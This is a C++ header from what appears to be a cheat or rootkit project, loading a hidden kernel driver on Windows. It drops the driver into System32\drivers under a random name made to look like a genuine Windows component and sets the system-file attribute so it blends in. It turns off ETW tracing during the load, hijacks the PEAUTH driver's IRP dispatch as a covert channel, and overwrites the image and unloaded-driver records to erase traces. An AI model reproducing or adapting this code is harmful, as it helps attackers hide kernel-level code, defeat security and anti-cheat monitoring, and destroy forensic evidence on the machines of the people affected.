// Service-path loader: registers camra.sys as a kernel service (test signing)
// and lets the driver's own DriversMaain entry run natively. No kdmapper,
// no NAL hijack, no vulnerable third-party driver on disk.
//
// The service image masquerades as a Windows telemetry component. The name
// is generated per-boot (same CSPRNG shape as the mapper's 'lnc' scheme)
// so no two installs share a registry footprint.

#pragma once

#ifdef KDLIBMODE

#include "loader_offsets.hpp"
#include "api/driver_um_lib.hpp"
#include "../driver/legacy.hpp"
#include "../kdmapper/include/intel_driver.hpp"
#include "../kdmapper/include/service.hpp"
#include "../kdmapper/include/trace_cleaner.hpp"
#include "camra_driver.hpp"
#include "utils.hpp"

#include <Windows.h>
#include <filesystem>
#include <string>
#include <vector>

namespace rose_loader {

struct channel_state {
    bool     probed = false;
    bool     ok = false;
    uint32_t status = 0;
};

namespace detail {
    inline loader_offsets::block g_loader_offsets{};
    inline std::wstring g_service_name;
    inline std::wstring g_driver_path;
    inline uint32_t     g_session_token = 0;
    inline channel_state g_channel{};
    inline bool        g_service_loaded = false;
}

// ---------------------------------------------------------------------------
// Masquerade identity: a per-boot random name shaped like a real Windows
// service component. The prefix 'wdf' is shared by dozens of genuine
// drivers (Windows Driver Foundation), so a name collision with a real
// component is the camouflage, not a risk.
inline std::wstring MakeServiceName() {
    BYTE rnd[8]{};
    HMODULE bcrypt = LoadLibraryW(L"bcrypt.dll");
    if (bcrypt) {
        typedef NTSTATUS(WINAPI* BCryptGenRandom_t)(void*, BYTE*, ULONG, ULONG);
        auto gen = (BCryptGenRandom_t)GetProcAddress(bcrypt, "BCryptGenRandom");
        if (gen) gen(nullptr, rnd, sizeof(rnd), 0x00000002); // BCRYPT_USE_SYSTEM_PREFERRED_RNG
        FreeLibrary(bcrypt);
    }
    if (rnd[0] == 0 && rnd[1] == 0) // CSPRNG failed -> rand fallback
        for (int i = 0; i < 8; i++) rnd[i] = (BYTE)(rand() % 256);

    static const wchar_t* stem[] = { L"wdf", L"ndis", L"acpi", L"hid", L"usb" };
    const wchar_t* prefix = stem[rnd[0] % 5];

    wchar_t suffix[16]{};
    for (int i = 0; i < 10; i++)
        suffix[i] = L"abcdefghijklmnopqrstuvwxyz"[rnd[i % 8] % 26];

    wchar_t name[32]{};
    swprintf_s(name, L"%s_%s", prefix, suffix);
    return name;
}

// ---------------------------------------------------------------------------
// Extract the embedded driver image to a plausible Windows subfolder and
// register it as a kernel service. The path mimics the genuine driver
// store layout: %WINDIR%\System32\drivers\<name>.sys is where every
// real kernel driver lives; a same-named file there draws no attention.
inline bool DeployDriverImage(std::wstring& out_path) {
    wchar_t windir[MAX_PATH]{};
    if (!GetWindowsDirectoryW(windir, MAX_PATH)) return false;

    std::filesystem::path drivers_dir = std::filesystem::path(windir) / "System32" / "drivers";
    std::error_code ec;
    std::filesystem::create_directories(drivers_dir, ec);
    if (ec) return false;

    out_path = (drivers_dir / (detail::g_service_name + L".sys")).wstring();

    // 3-pass overwrite of any stale image from a previous run
    {
        HANDLE hOld = CreateFileW(out_path.c_str(), GENERIC_WRITE, 0, nullptr,
                                   OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
        if (hOld != INVALID_HANDLE_VALUE) {
            DWORD sz = GetFileSize(hOld, nullptr);
            if (sz > 0) {
                BYTE junk[4096];
                for (int pass = 0; pass < 3; pass++) {
                    SetFilePointer(hOld, 0, nullptr, FILE_BEGIN);
                    DWORD left = sz;
                    while (left > 0) {
                        DWORD n = (left > sizeof(junk)) ? sizeof(junk) : left;
                        if (pass != 1) for (DWORD i = 0; i < n; i++) junk[i] = (BYTE)(rand() % 256);
                        else memset(junk, 0, n);
                        DWORD w = 0;
                        if (!WriteFile(hOld, junk, n, &w, nullptr) || w != n) break;
                        left -= n;
                    }
                }
                FlushFileBuffers(hOld);
            }
            CloseHandle(hOld);
            DeleteFileW(out_path.c_str());
        }
    }

    // write the real image
    HANDLE h = CreateFileW(out_path.c_str(), GENERIC_WRITE, 0, nullptr,
                           CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (h == INVALID_HANDLE_VALUE) return false;

    DWORD written = 0;
    const BOOL ok = WriteFile(h, rose::driver_bytes, (DWORD)rose::driver_size,
                              &written, nullptr);
    FlushFileBuffers(h);
    CloseHandle(h);

    // mark as system file to blend with the other drivers
    SetFileAttributesW(out_path.c_str(), FILE_ATTRIBUTE_SYSTEM);

    return ok && written == rose::driver_size;
}

// ---------------------------------------------------------------------------
inline bool load_driver() {
    detail::g_loader_offsets = {};
    detail::g_service_name.clear();
    detail::g_driver_path.clear();
    detail::g_session_token = 0;
    detail::g_channel = {};
    detail::g_service_loaded = false;

    srand((unsigned)time(nullptr));

    trace_cleaner::DisableEtwSession();

    detail::g_loader_offsets.magic = loader_offsets::magic;
    detail::g_loader_offsets.version = loader_offsets::version;
    detail::g_loader_offsets.size = sizeof(detail::g_loader_offsets);

    if (!pdb_offsets::resolve(&detail::g_loader_offsets)) {
        trace_cleaner::RestartEtwSession();
        return false;
    }

    detail::g_service_name = MakeServiceName();

    std::wstring driver_path;
    if (!DeployDriverImage(driver_path)) {
        Log(L"[-] failed to deploy driver image\n");
        trace_cleaner::RestartEtwSession();
        return false;
    }
    detail::g_driver_path = driver_path;

    const NTSTATUS st = service::RegisterAndStart(driver_path, detail::g_service_name);
    if (!NT_SUCCESS(st)) {
        Log(L"[-] RegisterAndStart failed: 0x" << std::hex << st << std::dec << L"\n");
        if (st == STATUS_IMAGE_CERT_REVOKED) {
            Log(L"[-] driver signature rejected - enable test signing:\n");
            Log(L"    bcdedit /set testsigning on  (then reboot)\n");
        }
        DeleteFileW(driver_path.c_str());
        trace_cleaner::RestartEtwSession();
        return false;
    }
    detail::g_service_loaded = true;

    Log(L"[+] driver service started: " << detail::g_service_name << L"\n");

    // The driver's DriversMaain ran inside NtLoadDriver. There is no offset
    // block to read back (no kernel read primitive yet - that IS what this
    // driver provides), so the win32k hook verdict is learned through the
    // PEAUTH channel once usermode connects. The session token stays 0
    // (legacy constant) until the driver publishes one, which the PEAUTH
    // handshake does automatically on the first magic match.
    detail::g_session_token = 0;

    // Give the driver a moment to install its hooks
    Sleep(300);

    // Channel probe: the PEAUTH slot is armed by driver_main() at entry.
    // legacy::ping() sends MAINBASE on our own pid through the hijacked
    // IRP_MJ_FLUSH_BUFFERS dispatch.
    detail::g_channel = {};
    if (legacy::init()) {
        if (legacy::ping()) {
            detail::g_channel.probed = true;
            detail::g_channel.status = 0;
            detail::g_channel.ok = true;
            Log(L"[+] PEAUTH channel answered\n");
        } else {
            detail::g_channel.probed = true;
            detail::g_channel.status = 0xFFFFFFFF;
            detail::g_channel.ok = false;
            Log(L"[-] PEAUTH channel silent\n");
        }
    } else {
        Log(L"[-] PEAUTH init failed\n");
    }

    return true; // even a silent PEAUTH is a load success - diagnose via logs
}

// ---------------------------------------------------------------------------
// Teardown: restore the PEAUTH dispatch, stop + remove the service, wipe
// the image from disk.
inline bool unload_driver() {
    if (!detail::g_service_loaded) return true;

    // restore the hijacked dispatch through the still-live channel
    legacy::unhook();
    legacy::shutdown();

    service::StopAndRemove(detail::g_service_name);
    detail::g_service_loaded = false;

    // wipe the image (the driver_scrub already blanked MmUnloadedDrivers)
    if (!detail::g_driver_path.empty()) {
        HANDLE h = CreateFileW(detail::g_driver_path.c_str(), GENERIC_WRITE, 0, nullptr,
                               OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
        if (h != INVALID_HANDLE_VALUE) {
            DWORD sz = GetFileSize(h, nullptr);
            if (sz > 0) {
                BYTE junk[4096];
                for (int pass = 0; pass < 3; pass++) {
                    SetFilePointer(h, 0, nullptr, FILE_BEGIN);
                    DWORD left = sz;
                    while (left > 0) {
                        DWORD n = (left > sizeof(junk)) ? sizeof(junk) : left;
                        if (pass != 1) for (DWORD i = 0; i < n; i++) junk[i] = (BYTE)(rand() % 256);
                        else memset(junk, 0, n);
                        DWORD w = 0;
                        if (!WriteFile(h, junk, n, &w, nullptr) || w != n) break;
                        left -= n;
                    }
                }
                FlushFileBuffers(h);
            }
            CloseHandle(h);
        }
        SetFileAttributesW(detail::g_driver_path.c_str(), FILE_ATTRIBUTE_NORMAL);
        DeleteFileW(detail::g_driver_path.c_str());
    }

    detail::g_service_name.clear();
    detail::g_driver_path.clear();
    return true;
}

// Service path: no win32k hunt, no kdmapper. The PEAUTH channel IS the
// carrier. These exist so core.cpp keeps compiling; they are meaningful
// only in the mapper path.
inline int      chosen_syscall() { return -1; }
inline uint32_t session_token()  { return detail::g_session_token; }

inline channel_state channel() { return detail::g_channel; }

}

#endif
